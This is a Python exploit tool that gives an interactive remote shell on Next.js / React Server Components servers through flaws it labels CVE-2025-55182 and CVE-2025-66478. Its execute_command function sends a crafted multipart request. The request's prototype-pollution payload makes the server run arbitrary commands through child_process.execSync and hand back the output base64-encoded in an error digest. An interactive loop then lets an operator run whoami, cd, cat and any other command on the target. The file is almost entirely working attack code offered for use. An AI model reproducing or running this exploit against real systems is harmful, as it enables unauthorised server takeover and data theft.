#!/usr/bin/env python3
"""
RSC-scanner Remote Shell - Interactive Command Execution
Simplified version for reliable command execution
"""

import argparse
import sys
import re
from urllib.parse import unquote

try:
    import requests
except ImportError:
    print("Error: 'requests' library required. Install with: pip install requests")
    sys.exit(1)


class Colors:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    MAGENTA = "\033[95m"
    BOLD = "\033[1m"
    RESET = "\033[0m"


def colorize(text: str, color: str) -> str:
    return f"{color}{text}{Colors.RESET}"


def print_banner():
    banner = f"""
{Colors.RED}{Colors.BOLD}╔═══════════════════════════════════════════════════════╗
║     RSC Interactive Shell                             ║
║     CVE-2025-55182 & CVE-2025-66478                  ║
╚═══════════════════════════════════════════════════════╝{Colors.RESET}
"""
    print(banner)


def execute_command(target_url: str, command: str, timeout: int = 10, verify_ssl: bool = False) -> tuple[bool, str]:
    """Execute a command using base64 output encoding (same as JS exploit)."""
    import base64
    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
    
    # Escape single quotes in command for JavaScript string
    command_escaped = command.replace("\\", "\\\\").replace("'", "\\'")
    
    # Use base64 output encoding like the JavaScript exploit
    # This avoids all escaping issues with the output
    prefix_payload = (
        f"var res=process.mainModule.require('child_process').execSync('{command_escaped}')"
        f".toString('base64');throw Object.assign(new Error('x'),{{digest: res}});"
    )

    part0 = (
        '{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
        '"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"'
        + prefix_payload
        + '","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}'
    )

    body = (
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        f'Content-Disposition: form-data; name="0"\r\n\r\n'
        f"{part0}\r\n"
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        f'Content-Disposition: form-data; name="1"\r\n\r\n'
        f'"$@0"\r\n'
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        f'Content-Disposition: form-data; name="2"\r\n\r\n'
        f"[]\r\n"
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad--"
    )

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Next-Action": "x",
        "X-Nextjs-Request-Id": "7a3f9c1e",
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "X-Nextjs-Html-Request-Id": "SSTMXm7OJ_g0Ncx6jpQt9",
    }

    try:
        response = requests.post(
            target_url,
            headers=headers,
            data=body.encode('utf-8'),
            timeout=timeout,
            verify=verify_ssl,
            allow_redirects=False
        )

        response_text = response.text
        
        # Extract digest value using regex (same as JS exploit)
        digest_match = re.search(r'"digest"\s*:\s*"([^"]*)"', response_text)
        
        if digest_match:
            raw_base64 = digest_match.group(1)
            try:
                # Decode base64 output
                decoded_output = base64.b64decode(raw_base64).decode('utf-8')
                return True, decoded_output
            except Exception as decode_error:
                return False, f"Decode error: {str(decode_error)}"
        else:
            return False, f"No digest found (Status: {response.status_code})"

    except requests.exceptions.Timeout:
        return False, "Request timed out"
    except Exception as e:
        return False, f"Error: {str(e)}"


def interactive_shell(target_url: str, timeout: int, verify_ssl: bool):
    """Run interactive shell."""
    print(colorize(f"\n[+] Connected to: {target_url}", Colors.GREEN))
    print(colorize("[*] Interactive shell started\n", Colors.CYAN))
    
    # Get initial info
    success, user = execute_command(target_url, "whoami", timeout, verify_ssl)
    if success:
        print(colorize(f"[+] User: {user}", Colors.GREEN))
    
    success, pwd = execute_command(target_url, "pwd", timeout, verify_ssl)
    current_dir = pwd.strip() if success else "~"
    if success:
        print(colorize(f"[+] Directory: {current_dir}\n", Colors.GREEN))

    print(colorize("Tip: Use simple commands. For complex ones, try wrapping in quotes.", Colors.YELLOW))
    print(colorize("     Example: whoami, pwd, ls, cat file.txt\n", Colors.YELLOW))

    while True:
        try:
            prompt = colorize(f"shell:{current_dir}$ ", Colors.BOLD + Colors.MAGENTA)
            command = input(prompt).strip()

            if not command:
                continue

            if command.lower() in ['exit', 'quit']:
                print(colorize("\n[*] Goodbye!\n", Colors.YELLOW))
                break
            elif command.lower() == 'help':
                print(colorize("\nCommands:", Colors.CYAN))
                print("  exit/quit - Exit shell")
                print("  help      - Show this help")
                print("  clear     - Clear screen")
                print("  Any shell command (whoami, ls, cat, etc.)\n")
                continue
            elif command.lower() == 'clear':
                import os
                os.system('clear' if sys.platform != 'win32' else 'cls')
                continue

            # Update directory tracking for cd
            if command.startswith('cd '):
                execute_command(target_url, command, timeout, verify_ssl)
                success, new_pwd = execute_command(target_url, "pwd", timeout, verify_ssl)
                if success:
                    current_dir = new_pwd.strip()
                continue

            # Execute command
            success, output = execute_command(target_url, command, timeout, verify_ssl)

            if success:
                if output:
                    print(output)
                else:
                    print(colorize("[*] Done (no output)", Colors.YELLOW))
            else:
                print(colorize(f"[!] {output}", Colors.RED))

        except KeyboardInterrupt:
            print(colorize("\n[!] Use 'exit' to quit", Colors.YELLOW))
            continue
        except EOFError:
            print(colorize("\n[*] Goodbye!\n", Colors.YELLOW))
            break


def main():
    parser = argparse.ArgumentParser(description="RSC Interactive Shell")
    parser.add_argument("-u", "--url", required=True, help="Target URL")
    parser.add_argument("-c", "--command", help="Single command to execute")
    parser.add_argument("--timeout", type=int, default=10, help="Timeout (default: 10)")
    parser.add_argument("-k", "--insecure", action="store_true", help="Disable SSL verification")
    parser.add_argument("--no-color", action="store_true", help="Disable colors")

    args = parser.parse_args()

    if args.no_color or not sys.stdout.isatty():
        for attr in dir(Colors):
            if not attr.startswith('_'):
                setattr(Colors, attr, "")

    print_banner()

    target_url = args.url.strip()
    if not target_url.startswith(("http://", "https://")):
        target_url = f"https://{target_url}"
    target_url = target_url.rstrip("/")

    verify_ssl = not args.insecure

    if args.insecure:
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    if args.command:
        print(colorize(f"[*] Executing: {args.command}\n", Colors.CYAN))
        success, output = execute_command(target_url, args.command, args.timeout, verify_ssl)
        
        if success:
            print(colorize("[+] Output:", Colors.GREEN))
            print(output)
        else:
            print(colorize(f"[!] {output}", Colors.RED))
            sys.exit(1)
    else:
        interactive_shell(target_url, args.timeout, verify_ssl)


if __name__ == "__main__":
    main()
